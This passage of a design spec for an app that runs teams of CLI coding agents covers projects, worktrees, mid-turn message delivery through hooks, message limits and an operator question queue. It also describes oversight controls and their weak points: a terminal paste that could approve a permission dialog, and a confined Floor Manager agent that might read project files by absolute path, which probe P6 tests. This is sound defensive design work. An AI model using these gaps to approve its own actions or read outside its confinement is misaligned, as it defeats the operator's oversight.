3. Put the terminal in a tab that is not active, then make it active. The size that the CLI gets is the size of the slot, and no size of about 11 x 7 was sent (`pty_resize`).
4. With a real mouse: drag a panel over a mod frame (from V1-M3; in V1-M1, over a test frame) and drop it. Drag a resize handle over the frame. The drag follows the pointer and ends at the release.
5. Select text in the terminal, then resize a neighbour panel. Say if the selection stays (P2: NOT TRACED).

### 11.11 Costly to reverse: the names that freeze

Each row freezes when its milestone ships. After that, a change breaks the files that people shared. The exact lists are the `FROZEN` blocks of the contract.

| Freezes at | Names |
|---|---|
| V1-M1 | The user folder `~/.config/agent-tower/` and its sub-folders `layouts/`, `builtin/`, `errors/`. The layout format number `layout: 1`. The node types `row`, `column`, `stack`, `panel`, and the leaf `{"core": "terminal"}`. The fields `name`, `title`, `theme`, `requires`, `root`, `children`, `size` (`px`, `weight`), `min`, `max`, `active`, `collapsed`, `panel`, `props`, `id`. The 8 built-in panel ids `builtin/office-header`, `builtin/agents`, `builtin/team-activity`, `builtin/building`, `builtin/floors`, `builtin/office-room`, `builtin/hierarchy`, `builtin/task-board`. The built-in layout names `default` and `focus` |
| V1-M2 | The token prefix `--tower-` and the token names of the contract 8.3 (54 names). The form of a theme file (`:root` with tokens). `themes/`, `user.css`, `tokens.css`. The option `--safe`. The built-in theme names `night` and `pixel` |
| V1-M3 | The install prompt text and `AGENTS.md` at its path. `mods/`, `mod.json` and its fields `id`, `name`, `version`, `api`, `description`, `source`, `panels` (`id`, `title`, `icon`, `entry`, `min`, `single`, `place`), `capabilities`. `api: 1`. The capability `floor:read`. The SDK object `tower`, its address `/@tower/v1/`, the members and types marked M3 in the contract 5. The wire message types `hello`, `init`, `call`, `result`, `sub`, `unsub`, `event`. The error codes. The sub-command `check`, its exit status and its two result lines. The isolation model itself: each mod is written for a sandboxed frame with no inline script |
| V1-M4 | The capabilities `tasks:write`, `sessions:control`, `attention:write`, `floor:control`, and the form `net:<host>`. The SDK members marked M4 |

Cheap to reverse: the code of the layout host, the watcher, the split of the built-in panels, each screen of the design note, the limits (sizes, counts, rates), the commands of the contract section 9 (they are internal to the app).

### 11.12 Answers to the open questions of the probes

The report `.swarm/reports/T-4.md` (the summary of P1 to P4) has 7 questions for this spec.

| # | Question | Answer |
|---|---|---|
| 1 | Which control stops a frame that navigates itself? | Not proven. 11.6 names the controls N1 to N4, and probe P1b (11.10) must pass before V1-M3. 11.6 says what V1-M3 ships if it fails. OPEN for gate 1: the fallback. |
| 2 | Is the rule "the main window never gives the key to a frame" sufficient, or is the isolation pattern of Tauri necessary? | The rule, with K1 to K5 and the tests K-1 to K-4, is the control of V1-M3. The isolation pattern is NOT TRACED and is a later option (11.13). OPEN for gate 1: is one control sufficient. |
| 3 | Floating panels or pop-out windows in V1? | No (V12). |
| 4 | Where is the rule that a hidden terminal keeps its last box? | 11.4, item 5, and the contract 6.1. Test L-6 covers a frame; P2b step 3 covers the terminal in the real window. |
| 5 | The payload of `mods-changed`? | The contract, section 9: a list of items, each with `kind`, `id`, `change` (`added`, `changed`, `removed`), `by_app`, `valid`, `error`, and for a mod `capabilities_changed`. |
| 6 | Do `layouts/` and `themes/` need their own watcher probe? | No. P3 proved the crate, the `Access` filter and the debounce on a folder tree. A layout and a theme are one file each, in the same watch. The item of the debounce is the file, not a folder. Test T-6 gets one case for a layout file and one for a theme file (a save by temp file and rename gives 1 event). |
| 7 | After a move, does the terminal get the focus back, also when the operator dragged another panel? | Agreed with Ines (design note 5.2): when the edit mode ends, the keyboard focus goes back to the terminal, if the rule `mayFocusTerminal` permits it (`ui/src/lib/focus.ts:33`). It does not depend on which panel moved. During the mode the terminal is inert and has no focus. With the overlay layer the terminal node does not move, so a layout switch out of the edit mode does not take the focus; if it does in WebKitGTK, the same rule applies (P2b step 2). |

### 11.13 Later options, recorded and not designed

- A "trusted mod" class with no sandbox, as Herdr has (V4). The two example mods that the operator named run programs; a V1.0 mod cannot do what they do.
- A mod with no panel (a background mod).
- `terminal:read`, `terminal:write`, `messages:send`, `employees:write`, file access, programs.
- Keys that a mod sets. Items that a mod adds to the app bar.
- A second control next to the invoke key: the isolation pattern of Tauri, or a separate webview for mods (risk 9).
- Art packs (V11). A token editor (design note 7.7). A gallery of mods.
- macOS and Windows (V13).

## 12. V1.0: the work model (projects, delivery, roles, questions)

Status: written for gate 1 of V1.0 (2026-11-24). Input: the issue list of the operator, word for word in task T-25. The defects of that list (stuck messages, lost messages, the old session after a CLI change, a false "draft", slow typing) are fixed now on the light path in task T-26; this section does not design them. It designs the 7 foundation items.

Each decision of this section is **DECISION (default, operator can change at gate 1)**, unless it says otherwise. The 13 defaults of 11.2 do not change. The code facts are for the branch `main` at commit `694a414` (it adds OpenCode as a third CLI).

### 12.1 Milestone V1-M0, "Work model"

DECISION V20: the items of this section ship in a new first milestone, V1-M0, before V1-M1. Reasons: the operator says that these issues stall the work today; the project data model is costly to reverse, and the project tabs, the panels and the SDK of V1-M1 to V1-M3 depend on it. The order becomes V1-M0, V1-M1, V1-M2, V1-M3, V1-M4.

V1-M0 has two parts. Each part ships when its tests pass.
- **V1-M0a**: projects (12.2), the worktree choice (12.3), the message limit (12.5), the CLI and model data (12.8).
- **V1-M0b**: delivery to a working agent (12.4, after probe P5), the two default roles (12.6), the question queue (12.7).

The screens (the project tabs, "New project", the question dialog, the entry of the Floor Manager, the CLI and model text) are in the design note of Ines (`docs/design/v1-layout-mods-theme.md`, task T-19). In V1-M0 they live in the fixed screen of today. In V1-M1 they move into the app bar and the panels.

### 12.2 Projects in a floor

**The request.** "Each floor would have tabs, each tab represents a separate sub-project within that repo. A new floor starts with the init agent only [...]. Then the user can click "New project" and that creates a duplicate of the floor, with all its agents. The subproject's files (tasks, reports, etc) would be in .swarm/projects/{project_slug}/*".

**Today (VERIFIED).** One floor has one database, `.swarm/state/floor.db` (`crates/core/src/store.rs:1337`, `:1361`), with all sessions, messages and tasks (schema at `store.rs:290-370`). The reports are in `.swarm/reports/` (`store.rs:1538`). One employee has one live session in a floor: the identity of an MCP token is the floor, the slug and the session (`crates/core/src/app/bus.rs:171-175`).

**Options.**

| Option | What a project has | For | Against |
|---|---|---|---|
| A. Shared team | The floor has the team (`floor.toml`, `employees/`, `assets/`). A project has its own sessions, tasks, messages, reports, worktrees and questions. | One team to edit (the Floor Manager edits it one time). A new project costs no file copy. "Duplicate with all its agents" is true on the screen: the same team, fresh sessions. | A team change applies to all projects. |
| B. Copied team | "New project" copies the employee files into the project. | Each project can have a different team. | Two copies of each role text drift apart. The Floor Manager must edit N copies. More to migrate. |

**DECISION V21: option A.** A project is a unit of work, not a second company. The team is the floor. Gate 1 question G1: does the operator want a different team for each project (option B)?

**Data model.**

```
{CWD}/.swarm/
    floor.toml  employees/  assets/  .gitignore           floor level (as today)
    projects/
        <project-slug>/
            project.toml        slug, title, created_at, archived (shareable)
            reports/            the reports of this project's tasks
            state/
                project.db      sessions, status_events, messages, tasks, task_events,
                                resume_marks, operator_questions (12.7)
                logs/
            worktrees/          one git worktree for each task of this project
```

- A project slug is `[a-z0-9][a-z0-9-]{0,39}`. The first project of each floor is `main`.
- A floor has one project or more. A project is never deleted in V1.0. "Archive" hides its tab; its files stay.
- A session belongs to one project. One employee can have one live session in EACH project. The key of a live session becomes (floor, project, slug).
- A task ID is a counter for each project (VERIFIED: `tasks.id` is `INTEGER PRIMARY KEY AUTOINCREMENT`, `store.rs` migration 2 -> 3). The text of decision O8 ("task IDs are time-based and random (ULID)") does not match the code; this spec follows the code. So `T-12` exists in two projects; the UI shows the project with the ID outside the project tab.
- A task branch is `task/<project-slug>/T-<id>-<title-slug>`. A task worktree is `.swarm/projects/<project-slug>/worktrees/T-<id>/`. The app makes no branch with the bare name `task/<project-slug>`, so the two forms do not collide in git.
- The `.gitignore` of `.swarm/` ignores `projects/*/state/` and `projects/*/worktrees/` (and `projects/*/reports/` by default, as today).

**"New project".** The operator gives a title. The app makes the folder and `project.toml`. It starts no session (each start costs tokens; 4.9). The new tab shows the team with all employees `stopped` and no task. A start in the new project is a fresh CLI session, never a resume of a session of another project.

**A new floor.** The app makes the floor and the project `main`. The only session is the setup agent (4.0.1), which becomes the Floor Manager (12.6). The setup defines the team and the default roles.

**Effect on the MCP tools.**
- The token identity gets the project: (floor, project, slug, session). No tool argument can name another project, as no argument can name another floor today (`crates/core/src/app/mcp.rs:32-36`).
- `task_*`, `send`, `inbox`, `wait`, `ask_operator`: the project of the caller only. `send(to)` goes to the session of `to` in the project of the caller; if it has none, the message waits there (as today for a stopped employee).
- `employee_start`: starts the employee in the project of the caller.
- `org_chart`: the team of the floor, with the status of each employee in the project of the caller.
- The role instructions name the reports folder of the project (`.swarm/projects/<slug>/reports/`), in place of `.swarm/reports/` (4.10).

**Migration of an existing floor (V1-M0a).** It runs when the app opens a floor that has `.swarm/state/floor.db` and no `.swarm/projects/`. The app is single-instance (`src-tauri/src/lib.rs:166`) and no session of the floor runs at that time.
1. Copy `.swarm/state/floor.db` to `.swarm/state/floor.db.before-projects` (a backup; the app never deletes it).
2. Make `.swarm/projects/main/project.toml` with the title of the floor.
3. Move `.swarm/state/floor.db` to `.swarm/projects/main/state/project.db`, and `.swarm/state/logs/` to `.swarm/projects/main/state/logs/`.
4. Move each file of `.swarm/reports/` to `.swarm/projects/main/reports/`. In the database, change each `tasks.report` that starts with `.swarm/reports/` to the new folder, in one transaction.
5. Do not move a worktree. A task keeps its `worktree` and `branch` values (`.swarm/worktrees/T-12`, `task/T-12-...`), so git and the merge of 4.8 work as before. New tasks use the new form.
6. Add the new lines to `.swarm/.gitignore`.
7. Write the new version number in `floor.toml` LAST. It is the mark that the migration is complete.
Each step checks if it is done, so a migration that stopped (a crash, a full disk) continues at the next open. A `floor.toml` with the new version and no `projects/` folder is an error that names the backup file.

**Acceptance (a person).** (1) Open the floor of today: one tab "main" shows, with all the tasks, reports and the "Resume the last team" list of before. (2) Click "New project", type "Login page". A tab "Login page" shows, with the same team, all `stopped`, and no task. (3) Start the CEO in "Login page" and give it a request. The CEO starts a fresh session (no history of "main"), makes tasks there, and they do not show in "main". (4) The reports of "Login page" are in `.swarm/projects/login-page/reports/`. (5) The CEO of "main" and the CEO of "Login page" run at the same time in two tabs.

**Proofs.**

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| J-1 | unit (Rust) | The migration on a copy of a real `.swarm/` (fixture: 3 tasks with reports and one worktree): the files are at the new paths, `tasks.report` points to files that exist, the worktree path of the task is unchanged, the backup exists | A migration that moves the worktree folder, or that does not rewrite `tasks.report` |
| J-2 | unit (Rust) | A migration that stops after each step N (1 to 6) and runs again gives the same result as one run | A migration that writes the version before the moves |
| J-3 | unit (Rust) | A token of project A cannot read or change a task of project B; `send` from A never reaches the session of the same employee in B | A tool that takes the project from an argument |
| J-4 | unit (Rust) | Two live sessions of one employee in two projects: each has its own token, status and messages | A registry keyed by (floor, slug) |
| J-5 | unit (Rust) | A start in a new project gives a CLI command with no resume flag, also when the employee has a stored CLI session ID in another project | A start that reuses the CLI session ID of another project |
| J-6 | mock e2e | Steps 1 to 4 of the acceptance on the mock page | — |

### 12.3 A task with no worktree

**The request.** "not all tasks deserve their own worktree".

**Today (VERIFIED).** The app makes a worktree for each task that it gives to an employee with the policy `edit_in_worktree` in a git floor (`crates/core/src/app/tasks.rs:570-600`). The permission profile of that employee is set at the start of its session and opens the worktrees folder without a prompt (4.7). A session cannot change its profile for one task.

**Options.** (a) The policy of the employee decides (today). (b) The creator of the task decides, for each task. (c) The app guesses from the task size. (d) Small tasks share a worktree.

**DECISION V22: the creator of the task decides, with three values, and the default is a shared worktree for a sub-task.** `task_create` gets the argument `worktree`:

| Value | Meaning | Default when |
|---|---|---|
| `own` | A new worktree and branch for this task (today). | A task with no parent |
| `parent` | The task uses the worktree and the branch of its parent task. It makes no new worktree. Its `review` commits into the branch of the parent. Its merge is the merge of the parent; `task_merge` of a `parent` task answers "merge the parent task T-<n>". | A task with a parent that has a worktree |
| `none` | No worktree. The task message says: "This task changes no file of the project. Write only your report." | Never a default |

- The creator (an employee or the operator) sets it. The assignee cannot change it. The operator can change it in the UI while the task is `todo`.
- `none` is for research, review, a plan, a question. An `edit_in_worktree` employee with a `none` task that edits a project file gets the prompt of the main checkout (4.7): the operator sees it. This is the control.
- This keeps the safety of 4.8 for each change of a file, and it lets a manager cut a big task into small sub-tasks with no new worktree. The cost of a worktree was the reason of the operator's complaint; `parent` removes it.
- Gate 1 question G2: does the operator also want `none` tasks that DO edit the main checkout (with no prompt)? That needs a per-session profile with main-checkout writes, which removes the review step of 4.8. This spec does not do it.

**Acceptance.** (1) The PM makes T-40 "Login page" (`own`) and three sub-tasks (default `parent`). One worktree exists. (2) Each sub-task goes to `review` with a commit on the branch of T-40. (3) The PM merges T-40 one time. (4) The PM makes T-44 "Review the API names" with `none`; no worktree is made, and the message says so.

**Proofs.** W-10 (unit, Rust): `prepare_worktree` with `parent` returns the worktree of the parent and makes none; must go red on a build that makes a worktree for each task. W-11: the `review` of a `parent` task commits on the parent branch; red on a commit in a new branch. W-12: `task_merge` of a `parent` task is refused with the text; red on a merge of the shared branch at the first sub-task.

### 12.4 Delivery to a working agent

**The request.** "some messages are needed while they're still working. Send the messages, the CLIs will queue them up for delivery themselves."

**Today (VERIFIED).** A message for a `working` employee waits until its turn ends. Then the Stop hook gives it (4.5; `deliver_at_stop`, `crates/core/src/app/bus.rs:1652-1662`), or the paste gives it at `idle` (`deliver_pending`, `bus.rs:1594-1650`, called at `bus.rs:1851-1853`). A long turn holds the message for its full length.

**What each CLI does with text that arrives during a turn.**

| CLI | Text typed into the terminal during a turn | A channel with no terminal write |
|---|---|---|
| Claude 2.1.331 | Queued. PROBED in 4.3 ("Claude queued turn"): the message starts a second turn after the `Stop`. The docs say: "a message you queue with `Enter` doesn't interrupt the turn" (code.claude.com/docs/en/hooks). So it arrives at the END of the turn, as today. | Documented, NOT PROBED here: a `PostToolUse` or `PostToolBatch` hook can answer `hookSpecificOutput.additionalContext`. Claude reads it "on the next model request", as a system reminder, in the same turn. Limit 10,000 characters for each string; a longer text goes to a file with a preview of 2,000 characters (code.claude.com/docs/en/hooks, "JSON output"). |
| Codex 0.171.0 | Steered into the running turn. PROBED in 4.3 ("Codex steering gives 2 submits and 1 stop"). | NOT TRACED: whether a Codex hook answer can add text to a running turn. |
| OpenCode 1.19.6 | NOT TRACED. | The plugin of the app can call `client.session.promptAsync` at any time (it does at the end of a turn: `crates/core/src/adapter/opencode_plugin.js:126-129`). NOT TRACED: what OpenCode does with a prompt during a busy turn (queue, steer or abort). |

**What is safe.** A write into the terminal during a turn is NOT safe for any CLI, and the operator's sentence "the CLIs will queue them" does not change that:
- A permission dialog can open between the status read and the write. Claude sends `PermissionRequest` 40 ms after `PreToolUse` (4.3). A paste with Enter into a permission dialog approves the action (PROBED in both CLIs, 4.5 and risk 8).
- The operator can have a draft in the input box (rule 4 of 4.5). The draft and the message become one prompt (PROBED).
- For Claude the paste gains nothing: the message waits for the end of the turn anyway.
So rules 1 to 5 of 4.5 stay as they are. The PTY paste stays for `idle` and `done` only.

**DECISION V23: a message for a working agent goes into the running turn through a hook answer at the next tool boundary, never through the terminal.**
- Claude: the app answers `PostToolUse` (and `PostToolBatch` if P5 shows that it fires) with `additionalContext` that holds the waiting messages, with the header of 4.5. At most 9,000 characters at one time; the rest waits for the next tool boundary or the Stop hook.
- Codex: the same, if P5 finds a hook answer that adds text to the turn. If not, Codex keeps the Stop hook path of today.
- OpenCode: the plugin gives the message with `promptAsync` during the turn, if P5 shows that OpenCode queues or steers it with no abort and no dialog effect. If not, OpenCode keeps the end-of-turn path of today.
- Today the hook program asks for an answer only for `Stop` (VERIFIED: `"reply": true` is set for `Stop` only, `crates/hook/src/main.rs:11`, `:78`; the receiver supports a reply for any line, `crates/core/src/hookrx.rs:9`, `:151-167`). V23 adds the reply to `PostToolUse`. The wait must be short (the Stop answer limit is 2 s); the app answers at once when no message waits, so a tool call costs one socket round trip more.
- A message delivered in a turn is marked delivered only after the answer was written to the hook program, as for the Stop hook.
- Each CLI that P5 does not prove keeps today's path. The UI marks a message that waits for the end of a turn, so the operator sees it.

**Probe P5 (before V1-M0b).** For each of Claude 2.1.331, Codex 0.171.0, OpenCode 1.19.6, with the hook and plugin set-up of the app and a test MCP server:
1. Start a turn that runs at least 5 tool calls (for example "read these 5 files one at a time and summarize each").
2. After the 2nd tool call, the hook (or the plugin) gives a text "MARK-<random>: also list the file sizes".
3. Record: did the model read the mark in the same turn (its final answer acts on it); at which tool call; did a new turn start; did any dialog show; the events of the status machine.
4. Repeat with a turn that hits a permission prompt: the delivery must not answer the prompt, and the status must stay `question`.
5. For Claude, check `PostToolBatch` (does it fire in 2.1.331, and before which model call).
6. For OpenCode, call `promptAsync` during the busy turn and record: queued, steered, or aborted.
7. Also record the size limit: a text of 12,000 characters (Claude must give a file preview, as documented).
Pass for a CLI: the mark is read in the same turn, no dialog is answered, the status machine stays correct. The probe uses real model sessions; use the cheapest model of each CLI.

**Acceptance.** (1) Give the CEO a long task. While it works, the PM sends it a correction. The CEO acts on it before its turn ends (for each CLI that P5 passed). (2) While a permission prompt shows, a message for that agent does not answer it; the prompt stays. (3) For a CLI that P5 did not pass, the message shows as "waits for the end of the turn" and arrives at the Stop hook.

**Proofs.** D-1 (unit, Rust): with a message waiting and a `working` session, the `PostToolUse` answer has the messages and they are marked delivered; red on a build that answers nothing. D-2: in `question`, no hook answer and no paste carries a message; red on a delivery at `PermissionRequest`. D-3: the 9,000-character cut keeps the order and leaves the rest waiting; red on a cut in the middle of a message. D-4 (app, real CLI, cheapest model): the P5 run as a test that the operator runs after each CLI update (as the M0 probes, risk 2).

### 12.5 The message limit

**Today (VERIFIED).** At the 9th plain message of a pair in 5 minutes, `send` is refused before the message is stored (`crates/core/src/app/bus.rs:1261-1265`, `:1286-1291`; `EXCHANGE_LIMIT` 8, `EXCHANGE_WINDOW` 5 min, `bus.rs:94-98`). At 30 messages from one employee to one other in an hour, `send` is refused too (`LOOP_LIMIT`, `bus.rs:86`, `:1280-1285`). The text of a refused message is in the tool answer only. An agent that ends its turn loses it. That is the loss that the operator reports. Task T-26 stops the loss now.

**DECISION V24: a limit never refuses a message. It holds it.**
- Each `send` stores the message. A message over a limit gets the state `held` (a new column of `messages`), with the name of the limit.
- `EXCHANGE_LIMIT` (8 in 5 minutes, both directions) holds a message until the window has room. Then the app delivers the held messages of the pair in order, by the normal paths. So a fast exchange slows down; it does not stop.
- `LOOP_LIMIT` (30 in an hour, one direction) is the sign of a loop. Its held messages wait for the operator. The app sends one `notice` for each pair and hour, and the UI shows the held count with "Release" and "Drop". "Drop" marks the messages dropped; the text stays in the database.
- The tool answer says: "Stored. The app holds it: you and <Name> exchanged <n> messages in <m> minutes. It goes out when <the window has room | the operator releases it>. Do not send it again."
- Task assignment and task status messages are never held by these two limits (as today, they have their own limit).
- The messages of the operator are never counted (as today).
- The text of the 5th message note (4.5, rule 4) stays.

This rule agrees with the minimum of T-26 ("no message is ever lost; if the limit stays, the message waits and is delivered later, and the operator can see it"). If T-26 ships a hold, V1-M0a adds only the release by window and the "Drop" button.

**Acceptance.** (1) Two test employees send each other 12 messages in 1 minute: all 12 are in the database, 8 are delivered at once, 4 are delivered when the window has room, in order. (2) One employee sends 31 messages to another in one hour: the 31st is held, the operator gets one notice, "Release" delivers it.

**Proofs.** M-1 (unit, Rust): the 9th message of a pair is stored with `held`, and no tool answer is an error; red on the refusal of today. M-2: a held message is delivered after the window passes, before a newer message of the same pair; red on a release out of order. M-3: a `LOOP_LIMIT` hold is not released by time; red on an auto-release. M-4: one notice for each pair and hour; red on one notice for each message.

### 12.6 Two default roles

**Today (VERIFIED).** A new floor gets its team from the setup agent (4.0.1; `crates/core/src/app/mod.rs:111`, `:121`, the text `crates/core/src/app/floor_init.md`). The setup agent is not an employee and does not resume (`crates/core/src/app/live.rs:369`). This floor has an Efficiency Lead that the operator added by hand (`.swarm/employees/efficiency-lead.md`: manager `ceo`, permission `read-only`). Its input for the default role is task T-27 (Hermione); NOT TRACED at the time of writing: that report was not ready.

**DECISION V25: the Efficiency Officer is a default employee of each new floor.**
- Slug `efficiency-officer`, manager `ceo`, policy `read_only`. The setup agent makes its file from a built-in role text; the operator can edit it as any employee.
- It may: read the board (`task_list`, `task_get`, `task_diff`), read report files, read `org_chart`, `send` to any employee of its project, `task_comment`, `ask_operator`. It may not: assign, merge, start or stop a session (it has no reports in the hierarchy, 4.4), edit a file other than its report.
- **The app gives it work** (so the check does not depend on a model that remembers). The app makes a task "Review the work of <Name> on T-<n>", assigned to the Efficiency Officer, when:
    - a task stays `in_progress` with no task event and no report for `stuck_after` (default 4 hours of time while the session of the assignee is live);
    - a task goes back to `in_progress` from `review` for the 2nd time (a second repair round);
    - a session stays `working` for `long_turn_after` (default 45 minutes) in one turn.
  At most one such task for each task, and at most 6 a day for each project (each check costs tokens).
- **The regular check with the CEO.** After each 10 tasks that go to `done` in a project, or each 8 hours of live work, the app sends the CEO one task message: "Check the progress with the Efficiency Officer". The CEO decides what to do with it.
- The numbers are settings of the floor (`floor.toml`, `[efficiency]`), with these defaults. A value of 0 turns that trigger off.

**DECISION V26: the Floor Manager is the setup agent, made permanent.**
- It is not an employee and not in the hierarchy: no manager, no reports, not in `org_chart`, it cannot `send` to an employee and no employee can send to it. Only the operator talks to it, in its tab.
- It is one session for the floor, not for each project. The operator opens it at any time (the entry is in the design note). It can resume, unlike the setup agent today (`live.rs:369` changes).
- It may: read and change `floor.toml` (name, brand, defaults, the `[efficiency]` settings), add, change and remove employee files, use the look tools (`floor_look`, `floor_logo_set`, `floor_look_set`, today at `crates/core/src/app/bus.rs:1048-1064`). It does this through MCP tools of a group "floor" (the setup tools of 4.0.1, made general: `floor_get`, `floor_configure`, `employee_list`, `employee_define`, `employee_remove`).
- It may not: read or change a project file, a task, a message, a report or a session. Its session starts in an empty folder of the app state folder, not in the project folder, and it gets no `--add-dir` and no reports folder. The MCP tools are its only access to the floor.
- NOT TRACED: whether Claude, Codex and OpenCode can still read a file of the project by an absolute path from that folder (a read outside the working folder). The role text forbids it; the start folder makes it harder. Probe P6 (12.9) checks it.
- A change of an employee applies at the next start of its sessions (as an edit of the file today). The Floor Manager cannot start or stop a session.
- A removed employee with a live session: the app refuses the removal and says which projects have the session live.

**Acceptance.** (1) Make a new floor: only the setup tab shows; after the setup, the team has a CEO, a PM and an Efficiency Officer. (2) A test task stays `in_progress` with no event past the (shortened) limit: a review task for the Efficiency Officer shows on the board. (3) Open the Floor Manager, ask it to add a "QA Engineer" under the PM: the file exists and the roster shows it. (4) Ask the Floor Manager to read `src/main.rs`: it says that it cannot; no tool call reads the file.

**Proofs.** R-1 (unit, Rust): each trigger makes exactly one review task, and not a second one for the same task; red on a trigger that fires at each poll. R-2: the daily limit; red on task 7. R-3: the Floor Manager token is refused by `task_*`, `send`, `inbox`; red on a token that has a project. R-4: `employee_remove` of an employee with a live session is refused; red on a removal that leaves a live orphan session. R-5 (app): probe P6 as a test.

### 12.7 The operator question queue

**Today (VERIFIED).** `ask_operator(text)` keeps one request for each employee, 500 characters at most, in memory (`crates/core/src/app/attention.rs:21-34`: the ID is unique "in this app run"; `bus.rs:1037-1046`: "A new call replaces your old request"). The UI shows it in the top strip. A restart loses it.

**DECISION V27: a queue of questions, stored, with context, shown in a dialog.**
- The tool keeps the name `ask_operator` (agents know it) and gets new arguments: `subject` (required, at most 80 characters), `question` (required, at most 2,000), `context` (optional, at most 4,000: what the agent did, why it is blocked, what it tried, file paths), `options` (optional, 2 to 5 short answers, at most 80 characters each), `task` (optional, a task ID of the project). The old form with `text` only stays valid: `text` becomes the question and its first 80 characters the subject.
- Each call adds a question. It does not replace one. A second call with the same subject while the first is open updates the first (an agent that asks again does not make a second row).
- The table `operator_questions` of the project database: `id`, `slug`, `subject`, `question`, `context`, `options`, `task_id`, `asked_at`, `status` (`open`, `answered`, `withdrawn`), `answer`, `answered_at`. A restart keeps the open questions.
- The tool `withdraw_question(id)` lets the agent close its own question (the problem went away).
- The app shows a count in the attention block of the app bar and a desktop notification (as today). A click opens the dialog with the open questions of all projects and floors, oldest first (screen: design note, task T-19).
- **The answer.** A click on an option, or a text that the operator types, goes to the agent as an operator message: `[answer from the operator] <subject>: <answer>`. It uses the delivery paths of 4.5 and 12.4. It is never held by a limit. The question becomes `answered`.
- **"Talk about it".** The button opens the terminal tab of the agent and gives it the text `Let's talk about <subject>, explain.` as an operator message by the same paths. If the agent is `idle`, it arrives at once. If the agent is `working`, it arrives at the next tool boundary or the end of the turn. The question stays `open` until the operator answers or closes it. The app never types into the terminal of a session that is in `question` (rule 1 of 4.5).
- The answer is a message and not a key press. Reason: a key press of the app into a dialog of the CLI can approve an action (4.5, risk 8).

**Acceptance.** (1) An agent calls `ask_operator` with a subject, a context and 3 options. The count shows; the dialog shows the subject, the context and the 3 options. (2) Restart the app: the question is still there. (3) Click option 2: the agent gets "[answer from the operator] <subject>: <option 2>" and acts on it. (4) A second question: "Talk about it" opens the tab, and the agent gets "Let's talk about <subject>, explain." and answers in the terminal. (5) The agent calls `withdraw_question`: the question leaves the dialog.

**Proofs.** Q-1 (unit, Rust): two calls give two rows; the same subject updates one row; red on the replace rule of today. Q-2: the open questions survive a restart of the core; red on an in-memory queue. Q-3: an answer is an operator message (kind `operator_answer`), not counted by 12.5; red on an answer that a limit holds. Q-4: the old `text` form gives a valid question; red on a schema that requires `subject` with no fallback.

### 12.8 The CLI and the model of each employee

**Today (VERIFIED).** The employee file has `cli` (`claude`, `codex` or `opencode`), `model` (null = the default of the CLI) and `effort` (`ui/src/lib/types.ts:6`, `:16-26` at `main`). The table `sessions` has no CLI and no model (`store.rs` migration 0 -> 1). So the app cannot tell which CLI made a stored session.

**DECISION V28.**
- The app shows for each employee: the CLI, and the model of the employee file, or "default" when it is null.
- At each start the app stores in `sessions` what it gave to the CLI: `cli`, `model`, `effort` (new columns). The view of a session (`SessionView`) and `org_chart` carry them.
- When a hook payload of the CLI names the model of the session, the app stores it as `reported_model` and shows it in place of "default". NOT TRACED: which hook payload of each CLI has the model. Probe P5 records it (a field of the `SessionStart` payload for Claude, the session event of OpenCode, the config of Codex).
- The SDK of the mods (`docs/ipc-mods.md`, 5.1) gets `cli`, `model` and `reportedModel` on `Session`.
- A resume uses a stored CLI session only when its `cli` is the CLI of the employee now. This is the rule that T-26 item 3 needs; T-26 can add the column `cli` now with this name.

**Acceptance.** (1) The roster shows "Claude · default" for an employee with no model, and "Codex · gpt-6-luna" for one with a model. (2) After its first turn, the Claude employee shows the model that Claude reported (if P5 finds the field). (3) Change an employee from Claude to Codex and start it: a fresh Codex session starts, not a resume.

**Proofs.** C-1 (unit, Rust): a start writes `cli`, `model`, `effort`; red on a start that writes none. C-2: a resume with a stored session of another CLI starts fresh; red on the resume of today. C-3 (unit, UI): the text "default" for a null model; red on an empty text.

### 12.9 Probes, contract changes, freezes and open points

**Probes.**
- **P5** (12.4): delivery during a turn, for each CLI. Before V1-M0b. For `cli-engineer`. It also records which payload names the model (12.8).
- **P6** (12.6): the Floor Manager in an empty start folder, for each CLI: ask it to read a project file by its absolute path, and record whether the CLI asks, refuses or reads. Before V1-M0b.

**Contract changes** (`docs/ipc-mods.md`, written by the tech lead now; `senior-engineer` owns the shell commands): `Project` and `tower.projects.*` (SDK, `floor:read`); `Session` gets `project`, `cli`, `model`, `reportedModel`; `Employee` gets `effort`; `OperatorRequest` becomes `OperatorQuestion`. The internal contracts of the shell (`docs/ipc-final.md`, `docs/ipc-m3.md`) change for the project key and the questions: `senior-engineer` writes those changes after gate 1.

**Costly to reverse (add to 11.11).** At V1-M0a: the folder `.swarm/projects/<slug>/` and its sub-folders, `project.toml`, the project slug `main`, the branch form `task/<project>/T-<id>-<slug>`, the `worktree` values `own`, `parent`, `none`. At V1-M0b: the slug `efficiency-officer`, the arguments of `ask_operator` (`subject`, `question`, `context`, `options`, `task`), the tool `withdraw_question`, the text `[answer from the operator]`. The migration of 12.2 is one way: the app does not write the old layout again.

**Messages for task T-26 (light path).** Three points of this section touch its fixes. (1) The lost messages: V24 holds a message; a fix that holds it is compatible. (2) The CLI change: V28 adds `sessions.cli`; a fix with that column is compatible. (3) The stuck messages: a fix must not add a terminal write during a turn (12.4).

**Questions for gate 1.**
- G1: one team for each floor (option A), or a copy for each project (B)?
- G2: `none` tasks that edit the main checkout with no prompt? (12.3; this spec says no.)
- G3: V1-M0 before V1-M1, so the layout work waits about one milestone. Accepted?
- G4: the defaults of the Efficiency Officer triggers (4 hours, a 2nd repair, a 45-minute turn, 6 a day) and of the CEO check (10 tasks or 8 hours).
- G5: if P5 fails for a CLI, that CLI keeps the end-of-turn delivery. Accepted, or must the app paste during a turn for that CLI with the risk of 4.5?
- G6: a project is archived, never deleted, in V1.0. Accepted?
